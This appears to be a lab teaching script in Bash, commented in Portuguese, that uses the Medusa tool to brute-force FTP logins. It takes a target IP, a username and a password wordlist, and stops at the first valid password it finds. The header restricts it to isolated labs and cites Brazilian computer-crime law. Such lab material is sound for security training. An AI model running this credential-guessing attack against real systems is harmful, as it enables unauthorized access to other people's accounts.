#!/usr/bin/env bash
#
# ftp_bruteforce.sh
# -----------------------------------------------------------------------------
# Simulação de ataque de força bruta contra o serviço FTP usando Medusa.
#
# ⚠️  USO EXCLUSIVAMENTE EDUCACIONAL / LABORATÓRIO ISOLADO.
#     Nunca execute contra sistemas de terceiros sem autorização explícita.
#     Lei nº 12.737/2012 (Lei Carolina Dieckmann) e Marco Civil da Internet.
# -----------------------------------------------------------------------------
set -euo pipefail

# --- Parâmetros (ajuste conforme seu laboratório) ---------------------------
TARGET_IP="${1:-192.168.56.101}"            # IP da máquina-alvo (VM de lab)
USER="${2:-admin}"                           # Usuário a testar
WORDLIST="${3:-wordlist/passwords.txt}"      # Caminho da wordlist
PORT="${4:-21}"                              # Porta do serviço FTP

# --- Verificações básicas ---------------------------------------------------
if ! command -v medusa >/dev/null 2>&1; then
    echo "[!] Medusa não encontrado. Instale com: sudo apt install medusa -y"
    exit 1
fi

if [[ ! -f "${WORDLIST}" ]]; then
    echo "[!] Wordlist não encontrada: ${WORDLIST}"
    exit 1
fi

# --- Execução ----------------------------------------------------------------
echo "[*] Alvo .......: ${TARGET_IP}:${PORT}"
echo "[*] Usuário ....: ${USER}"
echo "[*] Wordlist ...: ${WORDLIST}"
echo "[*] Protocolo ..: FTP"
echo "[*] Iniciando ataque de força bruta (ambiente de laboratório)..."
echo

# -h  host alvo      -u  usuário      -P  arquivo de senhas
# -M  módulo (ftp)   -n  porta        -t  threads paralelas
# -f  para no primeiro par válido encontrado
medusa \
    -h "${TARGET_IP}" \
    -u "${USER}" \
    -P "${WORDLIST}" \
    -M ftp \
    -n "${PORT}" \
    -t 4 \
    -f

echo
echo "[*] Execução finalizada."
